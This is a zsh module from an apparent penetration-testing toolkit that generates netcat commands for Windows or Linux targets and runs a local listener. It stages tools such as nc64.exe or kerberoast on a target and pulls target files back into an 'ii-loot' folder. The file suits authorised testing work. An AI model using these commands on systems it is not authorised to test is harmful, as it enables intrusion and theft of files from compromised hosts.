# ii-module: fast-nc-cmdgen
# description: Netcat file delivery; generates target nc commands and runs a local listener

ii_fnc_resolve_var() {
  # Non-empty lowercase shell parameter first, then the live tmux ii_ value.
  local name="$1" val=''
  val="${(P)name:-}"
  if [[ -z "$val" && -n "${TMUX:-}" && $+commands[tmux] -eq 1 ]]; then
    val="$(tmux show-environment "ii_${name}" 2>/dev/null)" || val=''
    val="${val#ii_${name}=}"
  fi
  REPLY="$val"
}

ii_fnc_port_status() {
  # Exit codes: 0 free, 2 in use (EADDRINUSE), 3 permission denied (EACCES), 4 other.
  python3 -c '
import socket, sys
sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
try:
    sock.bind(("0.0.0.0", int(sys.argv[1])))
except OSError as exc:
    if exc.errno == 98:
        sys.exit(2)
    if exc.errno == 13:
        sys.exit(3)
    sys.exit(4)
finally:
    sock.close()
' "$1"
}

ii_fnc_pick_port() {
  # status is a read-only zsh special parameter; use port_status instead. The nc
  # default list is intentionally non-contiguous (common nc/reverse-shell ports).
  local wanted="${1:-}" port port_status=0 reasons=''
  if [[ -n "$wanted" ]]; then
    ii_fnc_port_status "$wanted" || port_status=$?
    case "$port_status" in
      0) REPLY="$wanted"; return 0 ;;
      2) print -u2 -- "ii: fast-nc-cmdgen: port $wanted is already in use"; return 1 ;;
      3) print -u2 -- "ii: fast-nc-cmdgen: cannot bind port $wanted (permission denied)"; return 1 ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: cannot bind port $wanted"; return 1 ;;
    esac
  fi
  for port in 443 1234 4444 8000 8888 9000 9001 9002 9003 9004; do
    port_status=0
    ii_fnc_port_status "$port" || port_status=$?
    case "$port_status" in
      0) REPLY="$port"; return 0 ;;
      2) reasons+="${reasons:+, }$port in use" ;;
      3) reasons+="${reasons:+, }$port permission denied" ;;
      *) reasons+="${reasons:+, }$port unavailable" ;;
    esac
  done
  print -u2 -- "ii: fast-nc-cmdgen: no free port in 443,1234,4444,8000,8888,9000-9004 (${reasons})"
  return 1
}

ii_fnc_target_cmd() {
  # $1 shell_type, $2 nc_path, $3 lhost, $4 port, $5 fpath, $6 mode (out=target receives, in=target sends).
  # powershell wraps in cmd /c because PS 5.1 ">" is UTF-16 Out-File and "<" is unsupported.
  # Download adds -q 0: traditional nc does not half-close on stdin EOF, so the
  # sender must quit itself or both sides hang (verified on Kali nc v1.10).
  local shell_type="$1" nc_path="$2" lhost_val="$3" port="$4" fpath="$5" mode="$6" inner
  if [[ "$mode" == out ]]; then
    inner="${nc_path} ${lhost_val} ${port} > ${fpath}"
  else
    inner="${nc_path} -q 0 ${lhost_val} ${port} < ${fpath}"
  fi
  case "$shell_type" in
    powershell) REPLY="cmd /c \"${inner}\"" ;;
    *) REPLY="$inner" ;;
  esac
}

ii_fnc_loot_name() {
  # $1 dir, $2 base filename; REPLY = next free path using uploadserver's "(N)" scheme.
  local dir="$1" base="$2" stem ext candidate n=0
  stem="${base%.*}"
  ext="${base##*.}"
  [[ "$stem" == "$base" ]] && ext=''
  candidate="${dir}/${base}"
  while [[ -e "$candidate" ]]; do
    n=$((n+1))
    if [[ -n "$ext" && "$ext" != "$base" ]]; then
      candidate="${dir}/${stem} (${n}).${ext}"
    else
      candidate="${dir}/${base} (${n})"
    fi
  done
  REPLY="$candidate"
}

ii_fnc_upload() {
  # Storage locals use _val suffixes so they do not shadow the globals that
  # ii_fnc_resolve_var looks up dynamically.
  local shell_type='' nc_path_val='' lfile_val='' rdir_val='' lport_val=''
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --nc-path) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --nc-path needs a value'; return 2; }; nc_path_val="$2"; shift ;;
      --lfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lfile needs a value'; return 2; }; lfile_val="$2"; shift ;;
      --rdir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --rdir needs a value'; return 2; }; rdir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: unknown upload option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-nc-cmdgen: usage: ii m fast-nc-cmdgen upload --shell (cmd|powershell|bash) --nc-path PATH [--lfile P] [--rdir D] [--lport N]'
      return 2 ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fnc_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$nc_path_val" ]]; then
    ii_fnc_resolve_var nc_path
    nc_path_val="$REPLY"
  fi
  [[ -n "$nc_path_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: nc_path is required (target nc location); use --nc-path PATH'; return 1; }

  if [[ -z "$lfile_val" ]]; then
    ii_fnc_resolve_var lfile
    lfile_val="$REPLY"
  fi
  if [[ -z "$lfile_val" ]]; then
    if ii_zsh_pick_local_file fast-nc-cmdgen 'nc64:nc64*.exe' 'nc32:nc32*.exe' 'kerberoas:kerberoast*'; then
      lfile_val="$REPLY"
    else
      print -u2 -- 'ii: fast-nc-cmdgen: no file selected'
      return 1
    fi
  fi
  [[ -f "$lfile_val" ]] || { print -u2 -- "ii: fast-nc-cmdgen: lfile is not a regular file: $lfile_val"; return 1; }
  local file_name="${lfile_val##*/}"

  local rdir_from_default=0
  if [[ -z "$rdir_val" ]]; then
    ii_fnc_resolve_var rdir
    rdir_val="$REPLY"
  fi
  if [[ -z "$rdir_val" ]]; then
    case "$shell_type" in
      cmd) rdir_val='%TEMP%' ;;
      powershell) rdir_val='$env:temp' ;;
      bash) rdir_val='/tmp' ;;
    esac
    rdir_from_default=1
  fi
  if (( rdir_from_default )) && [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
    print -r -- "target rdir: $rdir_val"
    if ii_pick_read_line 'confirm [Enter] or type new value> '; then
      [[ -n "$REPLY" ]] && rdir_val="$REPLY"
    fi
  fi

  local rfile rd
  case "$shell_type" in
    cmd|powershell) rfile="${rdir_val%\\}\\${file_name}" ;;
    bash)
      rd="${rdir_val%/}"
      [[ -n "$rd" ]] || rd='/'
      rfile="$rd/${file_name}"
      ;;
  esac

  if [[ -z "$lport_val" ]]; then
    ii_fnc_resolve_var lport
    lport_val="$REPLY"
  fi
  local port
  ii_fnc_pick_port "$lport_val" || return 1
  port="$REPLY"

  local bytes header
  bytes="$(wc -c <"$lfile_val" | tr -d '[:space:]')"
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  ii_fnc_target_cmd "$shell_type" "$nc_path_val" "$lhost_val" "$port" "$rfile" out
  local tcmd="$REPLY"

  if ii_zsh_color_enabled; then
    print -r -- $'\e[35m'"$header"$'\e[0m'
  else
    print -r -- "$header"
  fi
  print -r -- "$tcmd"

  (( $+commands[nc] )) || { print -u2 -- 'ii: fast-nc-cmdgen: required command not found: nc'; return 1; }
  print -r -- ''
  # -q 0: quit after the file is fully sent (stdin EOF); the target receiver
  # exits on the resulting EOF. Ctrl-C aborts at any time.
  print -r -- "sending ${file_name} (${bytes} bytes) on 0.0.0.0:${port}; listener auto-exits after transfer; verify the target file is ${bytes} bytes"
  nc -l -p "$port" -q 0 <"$lfile_val"
}

ii_fnc_download() {
  local shell_type='' nc_path_val='' rfile_val='' ldir_val='' lport_val=''
  while (( $# )); do
    case "$1" in
      --shell) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --shell needs a value'; return 2; }; shell_type="$2"; shift ;;
      --nc-path) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --nc-path needs a value'; return 2; }; nc_path_val="$2"; shift ;;
      --rfile) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --rfile needs a value'; return 2; }; rfile_val="$2"; shift ;;
      --ldir) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --ldir needs a value'; return 2; }; ldir_val="$2"; shift ;;
      --lport) [[ $# -gt 1 ]] || { print -u2 -- 'ii: fast-nc-cmdgen: --lport needs a value'; return 2; }; lport_val="$2"; shift ;;
      *) print -u2 -- "ii: fast-nc-cmdgen: unknown download option: $1"; return 2 ;;
    esac
    shift
  done
  case "$shell_type" in
    cmd|powershell|bash) ;;
    '')
      print -u2 -- 'ii: fast-nc-cmdgen: usage: ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) --nc-path PATH [--rfile P] [--ldir D] [--lport N]'
      return 2 ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unsupported shell type: $shell_type"; return 2 ;;
  esac

  local lhost_val=''
  ii_fnc_resolve_var lhost
  lhost_val="$REPLY"
  [[ -n "$lhost_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: lhost is not set; use ii s lhost <ip>'; return 1; }

  if [[ -z "$nc_path_val" ]]; then
    ii_fnc_resolve_var nc_path
    nc_path_val="$REPLY"
  fi
  [[ -n "$nc_path_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: nc_path is required (target nc location); use --nc-path PATH'; return 1; }

  if [[ -z "$rfile_val" ]]; then
    ii_fnc_resolve_var rfile
    rfile_val="$REPLY"
  fi
  [[ -n "$rfile_val" ]] || { print -u2 -- 'ii: fast-nc-cmdgen: rfile is required (target file path); use --rfile PATH'; return 1; }

  # A bare filename is joined with the shell-default target dir, confirmed when interactive.
  local rdir_default=''
  case "$shell_type" in
    cmd) rdir_default='%TEMP%' ;;
    powershell) rdir_default='$env:temp' ;;
    bash) rdir_default='/tmp' ;;
  esac
  # */* (not */) so absolute paths are not mistaken for bare filenames.
  if [[ "$rfile_val" != */* && "$rfile_val" != *\\* ]]; then
    case "$shell_type" in
      cmd|powershell) rfile_val="${rdir_default}\\${rfile_val}" ;;
      bash) rfile_val="${rdir_default}/${rfile_val}" ;;
    esac
    if [[ -t 0 || -n "${II_PICK_PROMPTS:-}" ]]; then
      print -r -- "target rfile: $rfile_val"
      if ii_pick_read_line 'confirm [Enter] or type new value> '; then
        [[ -n "$REPLY" ]] && rfile_val="$REPLY"
      fi
    fi
  fi

  local base="${rfile_val##*/}"
  base="${base##*\\}"

  if [[ -z "$ldir_val" ]]; then
    ii_fnc_resolve_var ldir
    ldir_val="$REPLY"
  fi
  if [[ -z "$ldir_val" ]]; then
    ldir_val="$(pwd)/ii-loot"
  fi

  if [[ -z "$lport_val" ]]; then
    ii_fnc_resolve_var lport
    lport_val="$REPLY"
  fi
  local port
  ii_fnc_pick_port "$lport_val" || return 1
  port="$REPLY"

  mkdir -p -- "$ldir_val" || { print -u2 -- "ii: fast-nc-cmdgen: cannot create ldir: $ldir_val"; return 1; }
  ii_fnc_loot_name "$ldir_val" "$base"
  local outfile="$REPLY"

  local header
  case "$shell_type" in
    cmd) header='[ Windows ]' ;;
    powershell) header='[ PowerShell ]' ;;
    bash) header='[ Bash ]' ;;
  esac

  ii_fnc_target_cmd "$shell_type" "$nc_path_val" "$lhost_val" "$port" "$rfile_val" in
  local tcmd="$REPLY"

  if ii_zsh_color_enabled; then
    print -r -- $'\e[35m'"$header"$'\e[0m'
  else
    print -r -- "$header"
  fi
  print -r -- "$tcmd"

  (( $+commands[nc] )) || { print -u2 -- 'ii: fast-nc-cmdgen: required command not found: nc'; return 1; }
  print -r -- ''
  # The target command carries -q 0 so the sender quits after sending; this
  # listener then exits on the resulting EOF. Ctrl-C aborts at any time.
  print -r -- "receiving ${base} into ${outfile} on 0.0.0.0:${port}; both sides auto-exit when the transfer finishes"
  nc -l -p "$port" -q 0 >"$outfile"
}

ii_module_fast_nc_cmdgen_run() {
  local subcommand="${1:-}"
  if [[ -z "$subcommand" ]]; then
    print -r -- 'usage: ii m fast-nc-cmdgen upload   --shell (cmd|powershell|bash) --nc-path PATH [--lfile P] [--rdir D] [--lport N]'
    print -r -- '       ii m fast-nc-cmdgen download --shell (cmd|powershell|bash) --nc-path PATH [--rfile P] [--ldir D] [--lport N]'
    return 0
  fi
  shift
  case "$subcommand" in
    upload) ii_fnc_upload "$@" ;;
    download) ii_fnc_download "$@" ;;
    *) print -u2 -- "ii: fast-nc-cmdgen: unknown subcommand: $subcommand"; return 2 ;;
  esac
}
